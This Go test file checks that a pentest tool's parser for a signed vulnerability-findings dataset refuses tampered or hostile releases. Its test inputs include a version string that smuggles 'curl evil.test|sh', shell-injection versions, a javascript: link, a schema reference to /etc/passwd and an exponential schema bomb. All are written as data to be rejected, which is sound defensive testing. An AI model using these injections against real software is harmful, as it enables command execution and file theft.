package vulnatrix

import (
	"crypto/sha256"
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"strings"
	"testing"

	"github.com/synt0x-lab/pentmax/internal/cwe"
	"github.com/synt0x-lab/pentmax/internal/findings"
	"github.com/synt0x-lab/pentmax/internal/markdown"
)

func release(tb testing.TB) Files {
	tb.Helper()
	read := func(name string) []byte {
		b, err := os.ReadFile("testdata/v0.1.0/" + name)
		if err != nil {
			tb.Fatal(err)
		}
		return b
	}
	return Files{Dataset: read(DatasetFile), Schema: read(SchemaFile), Checksums: read(ChecksumsFile)}
}

// signed returns the files with a SHA256SUMS that fits them.
func signed(dataset, schema []byte) Files {
	return Files{Dataset: dataset, Schema: schema, Checksums: fmt.Appendf(nil, "%x  %s\n%x  %s\n",
		sha256.Sum256(dataset), DatasetFile, sha256.Sum256(schema), SchemaFile)}
}

// edit changes the real dataset and fits the checksums.
func edit(t *testing.T, change func(d, first map[string]any)) Files {
	t.Helper()
	f := release(t)
	var d map[string]any
	if err := json.Unmarshal(f.Dataset, &d); err != nil {
		t.Fatal(err)
	}
	change(d, d["findings"].([]any)[0].(map[string]any))
	b, err := json.Marshal(d)
	if err != nil {
		t.Fatal(err)
	}
	return signed(b, f.Schema)
}

// laxSchema accepts every dataset, as a hostile release could.
const laxSchema = `{"$schema":"https://json-schema.org/draft/2020-12/schema"}`

func lax(f Files) Files { return signed(f.Dataset, []byte(laxSchema)) }

func TestParseRelease(t *testing.T) {
	t.Parallel()

	r, err := Parse(release(t))
	if err != nil {
		t.Fatal(err)
	}
	if r.Version != "0.1.0" || r.CWEVersion != "5.0" || r.CWEVersionDiffers() || len(r.Items) != 56 {
		t.Fatalf("version %s, CWE %s, %d items", r.Version, r.CWEVersion, len(r.Items))
	}
	if want := fmt.Sprintf("%x", sha256.Sum256(release(t).Checksums)); r.ChecksumsSHA256 != want {
		t.Errorf("SHA-256 of SHA256SUMS = %s, want %s", r.ChecksumsSHA256, want)
	}
	var warned []string
	typical := 0
	for _, it := range r.Items {
		if !it.Approved || it.Retired != nil || it.CWE == 0 || it.Note.CWEUnknown || it.Note.CWE != it.CWE {
			t.Errorf("%s: approved %t, retired %v, CWE %d, note %+v", it.ID, it.Approved, it.Retired, it.CWE, it.Note)
		}
		if len(cwe.Describe(it.CWE).Warnings) > 0 {
			warned = append(warned, it.ID)
			if it.Note.CWERationale == "" {
				t.Errorf("%s warns without a rationale", it.ID)
			}
		}
		if it.Note.TypicalCVSS != nil {
			typical++
		}
		// The summary is the first paragraph, and every reference is a link.
		d := markdown.Parse(it.Text.Description)
		if len(d.Children) < 2 || d.Children[0].Type != markdown.TypeParagraph {
			t.Errorf("%s: description starts with %+v", it.ID, d.Children[0])
		}
		for _, li := range markdown.Parse(it.Text.References).Children[0].Children {
			if n := li.Children; len(n) != 1 || n[0].Type != markdown.TypeLink || !strings.HasPrefix(n[0].Href, "https://") {
				t.Errorf("%s: reference %+v", it.ID, n)
			}
		}
	}
	if len(warned) != 1 || warned[0] != "VX-MISC-03" {
		t.Errorf("items with a CWE warning = %v, want exactly VX-MISC-03", warned)
	}
	if typical != 10 {
		t.Errorf("%d items with a typical CVSS, want 10", typical)
	}
}

func TestMapping(t *testing.T) {
	t.Parallel()

	r, err := Parse(edit(t, func(_, f map[string]any) {
		f["summary"] = "# *Not* a [heading](x) &copy; <b>"
		f["description"] = "Body.\n"
		f["impact"] = "Imp."
		f["remediation"] = "Fix."
		f["references"] = []any{map[string]any{"title": "A ] title", "url": "https://a.test/?a=1&copy;=2"}}
		f["cwe"] = map[string]any{"primary": 79, "related": []any{80, 81}, "rationale": "Because."}
		f["typicalCvss"] = map[string]any{
			"vector": "CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N", "rationale": "Typical.",
		}
	}))
	if err != nil {
		t.Fatal(err)
	}
	it := r.Items[0]
	if want := "\\# \\*Not\\* a \\[heading\\](x) &amp;copy; \\<b\\>\n\nBody."; it.Text.Description != want {
		t.Errorf("description = %q, want %q", it.Text.Description, want)
	}
	if it.Text.Impact != "Imp." || it.Text.Recommendation != "Fix." {
		t.Errorf("text = %+v", it.Text)
	}
	link := markdown.Parse(it.Text.References).Children[0].Children[0].Children[0]
	if link.Type != markdown.TypeLink || link.Href != "https://a.test/?a=1&copy;=2" || link.Children[0].Text != "A ] title" {
		t.Errorf("reference %q = %+v", it.Text.References, link)
	}
	n := it.Note
	if it.CWE != 79 || n.CWE != 79 || n.CWERationale != "Because." || len(n.CWERelated) != 2 || n.TypicalCVSS == nil || n.TypicalCVSS.Rationale != "Typical." {
		t.Errorf("CWE %d, note %+v", it.CWE, n)
	}
}

func TestParseUnknownCWE(t *testing.T) {
	t.Parallel()

	r, err := Parse(edit(t, func(d, f map[string]any) {
		d["cweVersion"] = "5.1"
		f["cwe"] = map[string]any{"primary": 99999}
	}))
	if err != nil {
		t.Fatal(err)
	}
	if it := r.Items[0]; it.CWE != 0 || !it.Note.CWEUnknown || it.Note.CWE != 99999 {
		t.Errorf("CWE %d, note %+v", it.CWE, it.Note)
	}
	if !r.CWEVersionDiffers() {
		t.Error("another CWE version is not reported")
	}
}

func TestParseRetiredAndDraft(t *testing.T) {
	t.Parallel()

	r, err := Parse(edit(t, func(d, f map[string]any) {
		f["retired"] = map[string]any{"since": "0.1.0", "reason": "Merged.", "replacedBy": "VX-MISC-01"}
		d["findings"].([]any)[1].(map[string]any)["review"] = map[string]any{"status": "draft"}
	}))
	if err != nil {
		t.Fatal(err)
	}
	if got := r.Items[0].Retired; got == nil || *got != (Retired{Since: "0.1.0", Reason: "Merged.", ReplacedBy: "VX-MISC-01"}) {
		t.Errorf("retired = %+v", got)
	}
	if r.Items[1].Approved {
		t.Error("a draft is approved")
	}
}

func TestParseUnknownOptionalField(t *testing.T) {
	t.Parallel()

	// A minor schema version may add fields; its own schema knows them.
	f := edit(t, func(d, f map[string]any) {
		d["schemaVersion"] = "1.3.0"
		f["newField"] = "x"
	})
	schema := strings.NewReplacer(`{ "const": "1.0.0"`, `{ "const": "1.3.0"`, `"owasp": {`, `"newField": { "type": "string" }, "owasp": {`).
		Replace(string(f.Schema))
	if _, err := Parse(signed(f.Dataset, []byte(schema))); err != nil {
		t.Error(err)
	}
}

func TestParseRefusesFiles(t *testing.T) {
	t.Parallel()

	good := release(t)
	sums := string(good.Checksums)
	without := func(name string) []byte {
		var out strings.Builder
		for line := range strings.Lines(sums) {
			if !strings.HasSuffix(line, "  "+name+"\n") {
				out.WriteString(line)
			}
		}
		return []byte(out.String())
	}
	for name, tt := range map[string]struct {
		files        Files
		file, reason string
	}{
		"no dataset":         {Files{Schema: good.Schema, Checksums: good.Checksums}, DatasetFile, ReasonEmpty},
		"no checksums":       {Files{Dataset: good.Dataset, Schema: good.Schema}, ChecksumsFile, ReasonEmpty},
		"dataset too large":  {signed(make([]byte, MaxDataset+1), good.Schema), DatasetFile, ReasonTooLarge},
		"schema too large":   {signed(good.Dataset, make([]byte, MaxSchema+1)), SchemaFile, ReasonTooLarge},
		"dataset not listed": {Files{good.Dataset, good.Schema, without(DatasetFile)}, DatasetFile, ReasonNotListed},
		"schema not listed":  {Files{good.Dataset, good.Schema, without(SchemaFile)}, SchemaFile, ReasonNotListed},
		"changed dataset":    {Files{append([]byte(" "), good.Dataset...), good.Schema, good.Checksums}, DatasetFile, ReasonMismatch},
		"changed schema":     {Files{good.Dataset, append([]byte(" "), good.Schema...), good.Checksums}, SchemaFile, ReasonMismatch},
		"swapped files":      {Files{good.Schema, good.Dataset[:MaxSchema], good.Checksums}, DatasetFile, ReasonMismatch},
		"listed twice":       {Files{good.Dataset, good.Schema, []byte(sums + sums)}, ChecksumsFile, ReasonDuplicate},
		"broken line":        {Files{good.Dataset, good.Schema, []byte(sums + "x\n")}, ChecksumsFile, ReasonMalformed},
		"path in checksums":  {Files{good.Dataset, good.Schema, []byte(strings.Replace(sums, "  vuln", "  ../vuln", 1))}, ChecksumsFile, ReasonMalformed},
		"Windows line ends":  {Files{good.Dataset, good.Schema, []byte(strings.ReplaceAll(sums, "\n", "\r\n"))}, ChecksumsFile, ReasonMalformed},
		"dataset not JSON":   {signed([]byte("{"), good.Schema), DatasetFile, ReasonMalformed},
		"two documents":      {signed([]byte("{} {}"), good.Schema), DatasetFile, ReasonMalformed},
		"dataset an array":   {signed([]byte("[]"), good.Schema), DatasetFile, ReasonInvalid},
		"schema not JSON":    {signed(good.Dataset, []byte("nope")), SchemaFile, ReasonMalformed},
		"schema a boolean":   {signed(good.Dataset, []byte("true")), SchemaFile, ReasonUnsupportedSchema},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			wantFileError(t, tt.files, tt.file, tt.reason, "")
		})
	}
}

func wantFileError(t *testing.T, f Files, file, reason, path string) {
	t.Helper()
	_, err := Parse(f)
	var fe *FileError
	if !errors.As(err, &fe) || fe.File != file || fe.Reason != reason || path != "" && fe.Path != path {
		t.Errorf("err = %v, want %s: %s: %s", err, file, path, reason)
	}
}

// Every field is checked by Pentmax itself: the schema comes from the same
// upload and may accept anything.
func TestParseRefusesContent(t *testing.T) {
	t.Parallel()

	set := func(k string, v any) func(d, f map[string]any) { return func(_, f map[string]any) { f[k] = v } }
	top := func(k string, v any) func(d, f map[string]any) { return func(d, _ map[string]any) { d[k] = v } }
	link := func(url string) func(d, f map[string]any) {
		return set("references", []any{map[string]any{"title": "T", "url": url}})
	}
	for name, tt := range map[string]struct {
		change       func(d, f map[string]any)
		reason, path string
	}{
		"schema version 2":       {top("schemaVersion", "2.0.0"), ReasonUnsupportedSchema, "schemaVersion"},
		"no schema version":      {func(d, _ map[string]any) { delete(d, "schemaVersion") }, ReasonUnsupportedSchema, "schemaVersion"},
		"command in the version": {top("datasetVersion", "0.1.0;curl evil.test|sh"), ReasonInvalid, "datasetVersion"},
		"new line in version":    {top("datasetVersion", "0.1.0\n"), ReasonInvalid, "datasetVersion"},
		"build metadata":         {top("datasetVersion", "0.1.0+a"), ReasonInvalid, "datasetVersion"},
		"CWE version":            {top("cweVersion", "x"), ReasonInvalid, "cweVersion"},
		"findings no list":       {top("findings", "x"), ReasonInvalid, "findings"},
		"finding no object":      {top("findings", []any{1}), ReasonInvalid, "findings[0]"},
		"same ID twice": {func(d, f map[string]any) {
			d["findings"] = append(d["findings"].([]any), f)
		}, ReasonDuplicate, "findings[56].id"},
		"too many":              {top("findings", make([]any, MaxFindings+1)), ReasonTooMany, "findings"},
		"ID":                    {set("id", "VX-<b>-01"), ReasonInvalid, "findings[0].id"},
		"field in another case": {func(_, f map[string]any) { f["Title"] = f["title"]; delete(f, "title") }, ReasonInvalid, "findings[0].title"},
		"title of two lines":    {set("title", "a\nb"), ReasonInvalid, "findings[0].title"},
		"title too long":        {set("title", strings.Repeat("a", 301)), ReasonInvalid, "findings[0].title"},
		"bidi in the title":     {set("title", "a\u202eb"), ReasonInvalid, "findings[0].title"},
		"empty impact":          {set("impact", " "), ReasonInvalid, "findings[0].impact"},
		"huge description":      {set("description", strings.Repeat("a", findings.MaxMarkdown)), ReasonInvalid, "findings[0].description"},
		"control character":     {set("remediation", "a\x00b"), ReasonInvalid, "findings[0].remediation"},
		"script link":           {link("javascript:alert(1)"), ReasonInvalid, "findings[0].references[0].url"},
		"http link":             {link("http://a.test"), ReasonInvalid, "findings[0].references[0].url"},
		"link breaks out":       {link("https://a.test/>)x"), ReasonInvalid, "findings[0].references[0].url"},
		"link with a password":  {link("https://u:p@a.test/"), ReasonInvalid, "findings[0].references[0].url"},
		"no CWE":                {func(_, f map[string]any) { delete(f, "cwe") }, ReasonInvalid, "findings[0].cwe"},
		"CWE as text":           {set("cwe", map[string]any{"primary": "79"}), ReasonInvalid, "findings[0].cwe.primary"},
		"negative CWE":          {set("cwe", map[string]any{"primary": -1}), ReasonInvalid, "findings[0].cwe.primary"},
		"huge CWE":              {set("cwe", map[string]any{"primary": 1e12}), ReasonInvalid, "findings[0].cwe.primary"},
		"related CWE":           {set("cwe", map[string]any{"primary": 79, "related": []any{0}}), ReasonInvalid, "findings[0].cwe.related[0]"},
		"CVSS": {
			set("typicalCvss", map[string]any{"vector": "CVSS:4.0/AV:X", "rationale": "r"}), ReasonInvalid,
			"findings[0].typicalCvss.vector",
		},
		"no review":      {func(_, f map[string]any) { delete(f, "review") }, ReasonInvalid, "findings[0].review"},
		"retired since":  {set("retired", map[string]any{"since": "x", "reason": "r"}), ReasonInvalid, "findings[0].retired.since"},
		"retired no why": {set("retired", map[string]any{"since": "0.1.0"}), ReasonInvalid, "findings[0].retired.reason"},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			wantFileError(t, lax(edit(t, tt.change)), DatasetFile, tt.reason, tt.path)
		})
	}
}

func TestParseRefusesSchemaViolation(t *testing.T) {
	t.Parallel()

	wantFileError(t, edit(t, func(_, f map[string]any) { f["extra"] = 1 }), DatasetFile, ReasonSchemaViolation, "findings[0]")
	wantFileError(t, edit(t, func(_, f map[string]any) { f["owasp"] = []any{"x"} }), DatasetFile, ReasonSchemaViolation, "findings[0].owasp[0]")
	// The rationale is plain text by the schema: only it knows this.
	wantFileError(t, edit(t, func(_, f map[string]any) { f["title"] = "=cmd()" }), DatasetFile, ReasonSchemaViolation, "findings[0].title")
}

func TestParseRefusesHostileSchema(t *testing.T) {
	t.Parallel()

	// Each definition uses the next one twice: 2^60 checks when it is run.
	var bomb strings.Builder
	bomb.WriteString(`{"$schema":"` + draft + `","$ref":"#/$defs/a0","$defs":{`)
	for i := range 60 {
		fmt.Fprintf(&bomb, `"a%d":{"allOf":[{"$ref":"#/$defs/a%d"},{"$ref":"#/$defs/a%d"}]},`, i, i+1, i+1)
	}
	bomb.WriteString(`"a60":{}}}`)
	with := func(rest string) string { return `{"$schema":"` + draft + `",` + rest + `}` }
	for name, schema := range map[string]string{
		"other draft":       `{"$schema":"http://json-schema.org/draft-07/schema#"}`,
		"no draft":          `{}`,
		"external ref":      with(`"$ref":"https://evil.test/s.json"`),
		"file ref":          with(`"$ref":"file:///etc/passwd"`),
		"ref to the root":   with(`"properties":{"a":{"$ref":"#"}}`),
		"unknown ref":       with(`"$ref":"#/$defs/nope"`),
		"cycle":             with(`"$ref":"#/$defs/a","$defs":{"a":{"items":{"$ref":"#/$defs/a"}}}`),
		"exponential":       bomb.String(),
		"dynamic reference": with(`"$dynamicRef":"#x"`),
		"nested identifier": with(`"properties":{"a":{"$id":"https://evil.test/"}}`),
		"long pattern":      with(`"pattern":"` + strings.Repeat("a", maxPattern+1) + `"`),
		"invalid pattern":   with(`"pattern":"("`),
		"deep":              with(`"a":` + strings.Repeat("[", 200) + strings.Repeat("]", 200)),
		"invalid keyword":   with(`"type":7`),
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			wantFileError(t, signed(release(t).Dataset, []byte(schema)), SchemaFile, ReasonUnsupportedSchema, "")
		})
	}
}

func TestVersions(t *testing.T) {
	t.Parallel()

	// In ascending order (the example of Semantic Versioning §11 and more).
	ordered := []string{
		"0.1.0", "0.1.1", "0.2.0", "0.10.0", "1.0.0-alpha", "1.0.0-alpha.1", "1.0.0-alpha.beta", "1.0.0-beta", "1.0.0-beta.2",
		"1.0.0-beta.11", "1.0.0-rc.1", "1.0.0", "1.0.1-0", "1.0.1",
	}
	for i, a := range ordered {
		if !ValidVersion(a) {
			t.Errorf("%s is refused", a)
		}
		for j, b := range ordered {
			if got := CompareVersions(a, b); (got < 0) != (i < j) || (got == 0) != (i == j) {
				t.Errorf("CompareVersions(%s, %s) = %d", a, b, got)
			}
		}
	}
	for _, v := range []string{
		"", "1", "1.0", "v1.0.0", "01.0.0", "1.0.0-", "1.0.0-01", "1.0.0-a..b", "1.0.0+b", "1.0.0 ", "1.0.0\n", "1.0.0-$(id)", "1.0.0-`id`",
		"1.0.0;id", "1.0.0-é", "1.0.0-" + strings.Repeat("a", 64), "9999999999.0.0",
	} {
		if ValidVersion(v) {
			t.Errorf("%q is accepted", v)
		}
		if cmd, err := VerifyCommand(v); err == nil {
			t.Errorf("a command for %q: %s", v, cmd)
		}
	}
}

func TestVerifyCommand(t *testing.T) {
	t.Parallel()

	got, err := VerifyCommand("0.1.0")
	if err != nil {
		t.Fatal(err)
	}
	const want = `cosign verify-blob SHA256SUMS \
  --bundle SHA256SUMS.sigstore.json \
  --certificate-identity https://github.com/synt0x-lab/vulnatrix/.github/workflows/release.yml@refs/tags/v0.1.0 \
  --certificate-oidc-issuer https://token.actions.githubusercontent.com`
	if got != want {
		t.Errorf("command = %s", got)
	}
}

func TestHash(t *testing.T) {
	t.Parallel()

	base := Hash(findings.TextInput{Title: "ab", Description: "c"}, 79)
	for name, other := range map[string][32]byte{
		"text moved": Hash(findings.TextInput{Title: "a", Description: "bc"}, 79),
		"other CWE":  Hash(findings.TextInput{Title: "ab", Description: "c"}, 80),
		"no CWE":     Hash(findings.TextInput{Title: "ab", Description: "c"}, 0),
	} {
		if other == base {
			t.Errorf("%s: same hash", name)
		}
	}
}
